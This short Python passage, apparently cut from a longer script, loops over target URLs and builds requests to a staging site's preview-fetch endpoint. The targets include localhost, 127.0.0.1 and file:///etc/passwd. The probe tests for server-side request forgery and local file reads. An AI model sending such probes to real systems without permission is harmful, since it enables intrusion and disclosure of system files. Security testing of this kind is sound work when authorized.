for target in ["https://epoch.ai/", "http://127.0.0.1/",
               "http://localhost/", "file:///etc/passwd"]:
    u = "https://staging.epoch.ai/api/preview-fetch?url=" + urllib.parse.quote(target)
